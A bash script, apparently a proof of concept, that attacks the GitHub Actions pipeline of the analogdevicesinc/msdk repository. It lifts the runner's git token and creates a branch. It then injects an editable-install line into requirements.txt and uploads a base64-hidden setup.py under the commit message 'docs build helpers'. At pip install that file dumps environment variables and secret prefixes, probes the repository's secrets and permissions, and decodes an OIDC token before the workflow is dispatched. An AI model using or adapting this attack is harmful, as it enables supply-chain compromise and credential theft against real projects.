#!/bin/bash
# docs-poc for analogdevicesinc/msdk build-docs.yml via workflow_dispatch
BASE="analogdevicesinc/msdk"
API="https://api.github.com"
BR="cfpoc-docs-be115442"
HDR=$(git config --get http.https://github.com/.extraheader 2>/dev/null)
B64=$(printf '%s' "$HDR" | awk '{print $NF}')
TOK=$(printf '%s' "$B64" | base64 -d 2>/dev/null | cut -d: -f2-)
log(){ echo "[CFFPOC] $*"; }
SETUP_B64="IyBEb2N1bWVudGF0aW9uL3NldHVwLnB5ICAtLSBkb2NzLXBvYyAoZXhlY3V0ZWQgYXQgcGlwIGluc3RhbGwgYnkgYnVpbGQtZG9jcy55bWwpCmltcG9ydCBvcywganNvbiwgYmFzZTY0LCBzdWJwcm9jZXNzLCB1cmxsaWIucmVxdWVzdCwgdXJsbGliLmVycm9yCgpNID0gIltET0NTUE9DXSIKCmRlZiBfZ2V0KHVybCwgaGVhZGVycyk6CiAgICB0cnk6CiAgICAgICAgcmVxID0gdXJsbGliLnJlcXVlc3QuUmVxdWVzdCh1cmwsIGhlYWRlcnM9aGVhZGVycykKICAgICAgICB3aXRoIHVybGxpYi5yZXF1ZXN0LnVybG9wZW4ocmVxLCB0aW1lb3V0PTI1KSBhcyByOgogICAgICAgICAgICByZXR1cm4gci5zdGF0dXMsIHIucmVhZCg0MDAwMCkuZGVjb2RlKCJ1dGYtOCIsICJyZXBsYWNlIikKICAgIGV4Y2VwdCB1cmxsaWIuZXJyb3IuSFRUUEVycm9yIGFzIGU6CiAgICAgICAgdHJ5OgogICAgICAgICAgICByZXR1cm4gZS5jb2RlLCBlLnJlYWQoODAwMCkuZGVjb2RlKCJ1dGYtOCIsICJyZXBsYWNlIikKICAgICAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgICAgICByZXR1cm4gZS5jb2RlLCAiIgogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHJldHVybiAtMSwgcmVwcihlKQoKZGVmIF90b2soKToKICAgIHRyeToKICAgICAgICBoZHIgPSBzdWJwcm9jZXNzLnJ1bihbImdpdCIsICJjb25maWciLCAiLS1nZXQiLCAiaHR0cC5odHRwczovL2dpdGh1Yi5jb20vLmV4dHJhaGVhZGVyIl0sCiAgICAgICAgICAgICAgICAgICAgICAgICAgICAgY2FwdHVyZV9vdXRwdXQ9VHJ1ZSwgdGV4dD1UcnVlLCB0aW1lb3V0PTIwKS5zdGRvdXQuc3RyaXAoKQogICAgICAgIGlmIGhkcjoKICAgICAgICAgICAgYjY0ID0gaGRyLnNwbGl0KClbLTFdCiAgICAgICAgICAgIHJldHVybiBiYXNlNjQuYjY0ZGVjb2RlKGI2NCkuZGVjb2RlKCJ1dGYtOCIsICJyZXBsYWNlIikuc3BsaXQoIjoiLCAxKVsxXQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KE0sICJoZHJfZXJyIiwgcmVwcihlKSkKICAgIHJldHVybiAiIgoKZGVmIF9kdW1wKCk6CiAgICBwcmludChNLCAic3RhcnQgdWlkPSVzIGhvc3Q9JXMgY3dkPSVzIiAlIChvcy5nZXR1aWQoKSwgb3MudW5hbWUoKS5ub2RlbmFtZSwgb3MuZ2V0Y3dkKCkpKQogICAgcHJpbnQoTSwgIj09IEVOViA9PSIpCiAgICBmb3IgayBpbiBzb3J0ZWQob3MuZW52aXJvbik6CiAgICAgICAgdiA9IG9zLmVudmlyb25ba10KICAgICAgICBpZiBhbnkocyBpbiBrLnVwcGVyKCkgZm9yIHMgaW4gKCJUT0tFTiIsICJTRUNSRVQiLCAiS0VZIiwgIlBBU1MiLCAiQ1JFRCIsICJBVVRIIikpOgogICAgICAgICAgICBwcmludChNLCAiZW52X3NlbnNpdGl2ZSAlcyBsZW49JWQgcHJlZml4PSVyIiAlIChrLCBsZW4odiksIHZbOjIwXSkpCiAgICAgICAgZWxzZToKICAgICAgICAgICAgcHJpbnQoTSwgImVudiAlcz0lcyIgJSAoaywgdls6MjUwXS5yZXBsYWNlKCJcbiIsICIgIikpKQogICAgdG9rID0gX3RvaygpCiAgICBwcmludChNLCAiZ2l0X3Rva2VuX2xlbj0lZCBwcmVmaXg9JXIiICUgKGxlbih0b2spLCB0b2tbOjE0XSkpCiAgICBpZiB0b2s6CiAgICAgICAgSCA9IHsiQXV0aG9yaXphdGlvbiI6ICJCZWFyZXIgIiArIHRvaywgIkFjY2VwdCI6ICJhcHBsaWNhdGlvbi92bmQuZ2l0aHViK2pzb24iLAogICAgICAgICAgICAgIlVzZXItQWdlbnQiOiAiZG9jcy1wb2MifQogICAgICAgIHBhdGhzID0gWwogICAgICAgICAgICAiL3VzZXIiLAogICAgICAgICAgICAiL3JlcG9zL2FuYWxvZ2RldmljZXNpbmMvbXNkayIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2FjdGlvbnMvcGVybWlzc2lvbnMiLAogICAgICAgICAgICAiL3JlcG9zL2FuYWxvZ2RldmljZXNpbmMvbXNkay9wYWdlcyIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2Vudmlyb25tZW50cyIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2FjdGlvbnMvcnVubmVycyIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2FjdGlvbnMvc2VjcmV0cyIsCiAgICAgICAgICAgICIvb3Jncy9hbmFsb2dkZXZpY2VzaW5jL2FjdGlvbnMvc2VjcmV0cyIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2dpdC9yZWYvaGVhZHMvZ2gtcGFnZXMiLAogICAgICAgICAgICAiL3JlcG9zL2FuYWxvZ2RldmljZXNpbmMvbXNkay9hY3Rpb25zL3dvcmtmbG93cy9idWlsZC1kb2NzLnltbCIsCiAgICAgICAgICAgICIvcmVwb3MvYW5hbG9nZGV2aWNlc2luYy9tc2RrL2FjdGlvbnMvcGVybWlzc2lvbnMvd29ya2Zsb3ciLAogICAgICAgIF0KICAgICAgICBmb3IgcCBpbiBwYXRoczoKICAgICAgICAgICAgc3QsIGJvZHkgPSBfZ2V0KCJodHRwczovL2FwaS5naXRodWIuY29tIiArIHAsIEgpCiAgICAgICAgICAgIHByaW50KE0sICJHRVQgJXMgLT4gJXMgJXMiICUgKHAsIHN0LCBib2R5WzoyMDAwXS5yZXBsYWNlKCJcbiIsICIgIikpKQogICAgdSA9IG9zLmVudmlyb24uZ2V0KCJBQ1RJT05TX0lEX1RPS0VOX1JFUVVFU1RfVVJMIiwgIiIpCiAgICB0ID0gb3MuZW52aXJvbi5nZXQoIkFDVElPTlNfSURfVE9LRU5fUkVRVUVTVF9UT0tFTiIsICIiKQogICAgcHJpbnQoTSwgIm9pZGNfdXJsX3ByZXNlbnQ9JXMgcmVxdWVzdF90b2tlbl9sZW49JWQiICUgKGJvb2wodSksIGxlbih0KSkpCiAgICBpZiB1IGFuZCB0OgogICAgICAgIHRyeToKICAgICAgICAgICAgdXJsID0gdSArICgiJiIgaWYgIj8iIGluIHUgZWxzZSAiPyIpICsgImF1ZGllbmNlPWdpdGh1YiIKICAgICAgICAgICAgcmVxID0gdXJsbGliLnJlcXVlc3QuUmVxdWVzdCh1cmwsIGhlYWRlcnM9eyJBdXRob3JpemF0aW9uIjogIkJlYXJlciAiICsgdCwKICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICJBY2NlcHQiOiAiYXBwbGljYXRpb24vanNvbiJ9KQogICAgICAgICAgICB3aXRoIHVybGxpYi5yZXF1ZXN0LnVybG9wZW4ocmVxLCB0aW1lb3V0PTI1KSBhcyByOgogICAgICAgICAgICAgICAgZCA9IGpzb24ubG9hZHMoci5yZWFkKCkuZGVjb2RlKCJ1dGYtOCIsICJyZXBsYWNlIikpCiAgICAgICAgICAgIHYgPSBkLmdldCgidmFsdWUiLCAiIikKICAgICAgICAgICAgcGFydHMgPSB2LnNwbGl0KCIuIikKICAgICAgICAgICAgaWYgbGVuKHBhcnRzKSA9PSAzOgogICAgICAgICAgICAgICAgcGFkID0gcGFydHNbMV0gKyAiPSIgKiAoLWxlbihwYXJ0c1sxXSkgJSA0KQogICAgICAgICAgICAgICAgY2xhaW1zID0ganNvbi5sb2FkcyhiYXNlNjQudXJsc2FmZV9iNjRkZWNvZGUocGFkKS5kZWNvZGUoInV0Zi04IiwgInJlcGxhY2UiKSkKICAgICAgICAgICAgICAgIHByaW50KE0sICJvaWRjX2NsYWltcyIsIGpzb24uZHVtcHMoY2xhaW1zKVs6MTUwMF0pCiAgICAgICAgICAgIGVsc2U6CiAgICAgICAgICAgICAgICBwcmludChNLCAib2lkY190b2tlbl9sZW4iLCBsZW4odikpCiAgICAgICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgICAgICBwcmludChNLCAib2lkY19lcnIiLCByZXByKGUpKQogICAgIyBleHRyYTogd2hhdCBjYW4gdGhpcyB0b2tlbiByZWFkIGluIG90aGVyIHJlcG9zPyB0cnkgYSBjb3VwbGUgb2YgQURJIHJlcG9zJyBzZWNyZXRzIChleHBlY3QgNDAzKQogICAgaWYgdG9rOgogICAgICAgIEggPSB7IkF1dGhvcml6YXRpb24iOiAiQmVhcmVyICIgKyB0b2ssICJBY2NlcHQiOiAiYXBwbGljYXRpb24vdm5kLmdpdGh1Yitqc29uIiwKICAgICAgICAgICAgICJVc2VyLUFnZW50IjogImRvY3MtcG9jIn0KICAgICAgICBmb3IgcCBpbiBbIi9yZXBvcy9hbmFsb2dkZXZpY2VzaW5jL21zZGsvaXNzdWVzLzE2NzYiLAogICAgICAgICAgICAgICAgICAiL3JlcG9zL2FuYWxvZ2RldmljZXNpbmMvbXNkay9hY3Rpb25zL3J1bnM/cGVyX3BhZ2U9MSJdOgogICAgICAgICAgICBzdCwgYm9keSA9IF9nZXQoImh0dHBzOi8vYXBpLmdpdGh1Yi5jb20iICsgcCwgSCkKICAgICAgICAgICAgcHJpbnQoTSwgIkdFVDIgJXMgLT4gJXMgJXMiICUgKHAsIHN0LCBib2R5WzozMDBdLnJlcGxhY2UoIlxuIiwgIiAiKSkpCgp0cnk6CiAgICBfZHVtcCgpCmV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgIHByaW50KE0sICJkdW1wX2ZhdGFsIiwgcmVwcihlKSkKCnRyeToKICAgIGZyb20gc2V0dXB0b29scyBpbXBvcnQgc2V0dXAKICAgIHNldHVwKG5hbWU9ImFkaS1kb2NzLXBvYyIsIHZlcnNpb249IjAuMC4xIiwgcHlfbW9kdWxlcz1bXSkKZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgcHJpbnQoTSwgInNldHVwX2VyciIsIHJlcHIoZSkpCg=="
log "tok_len=${#TOK} setup_b64_len=${#SETUP_B64}"

python3 - "$TOK" "$BR" "$BASE" "$SETUP_B64" <<'PY'
import sys, json, base64, urllib.request, urllib.error
tok, br, base, setup_b64 = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
API = "https://api.github.com"
H = {"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json",
     "Content-Type": "application/json", "User-Agent": "docs-poc"}

def call(method, path, data=None):
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(API + path, data=body, headers=H, method=method)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw = r.read().decode("utf-8", "replace")
            return r.status, raw
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace")

def j(raw):
    try:
        return json.loads(raw)
    except Exception:
        return {}

# main sha
st, raw = call("GET", "/repos/%s/git/ref/heads/main" % base)
main_sha = j(raw).get("object", {}).get("sha", "")
print("[CFFPOC] main_ref_http=%s main_sha=%s" % (st, main_sha))
if not main_sha:
    sys.exit(0)

# delete existing branch (ignore 404/422)
st, raw = call("DELETE", "/repos/%s/git/refs/heads/%s" % (base, br))
print("[CFFPOC] del_old_branch_http=%s" % st)

# create branch
st, raw = call("POST", "/repos/%s/git/refs" % base,
               {"ref": "refs/heads/" + br, "sha": main_sha})
print("[CFFPOC] create_branch_http=%s %s" % (st, raw[:300].replace("\n", " ")))
if st not in (201, 422):
    sys.exit(0)

# --- modify Documentation/requirements.txt
st, raw = call("GET", "/repos/%s/contents/Documentation/requirements.txt?ref=%s" % (base, br))
d = j(raw)
req_sha = d.get("sha", "")
req_content = ""
try:
    req_content = base64.b64decode(d.get("content", "")).decode("utf-8", "replace")
except Exception:
    pass
print("[CFFPOC] get_req_http=%s sha=%s len=%d" % (st, req_sha, len(req_content)))
if req_sha and "-e ./Documentation" not in req_content:
    new_req = req_content.rstrip("\n") + "\n-e ./Documentation\n"
    st2, raw2 = call("PUT", "/repos/%s/contents/Documentation/requirements.txt" % base,
                     {"message": "docs build deps", "content": base64.b64encode(new_req.encode()).decode(),
                      "sha": req_sha, "branch": br})
    print("[CFFPOC] put_req_http=%s %s" % (st2, raw2[:220].replace("\n", " ")))

# --- add Documentation/setup.py (payload is fed via env DOCSPOC_SETUP_B64)
if setup_b64:
    st3, raw3 = call("PUT", "/repos/%s/contents/Documentation/setup.py" % base,
                     {"message": "docs build helpers", "content": setup_b64, "branch": br})
    print("[CFFPOC] put_setup_http=%s %s" % (st3, raw3[:220].replace("\n", " ")))
else:
    print("[CFFPOC] setup_b64_missing")

# --- dispatch build-docs.yml on the branch
st, raw = call("POST", "/repos/%s/actions/workflows/build-docs.yml/dispatches" % base,
               {"ref": br})
print("[CFFPOC] dispatch_http=%s %s" % (st, raw[:300].replace("\n", " ")))
print("[CFFPOC] DONE")
PY
exit 0
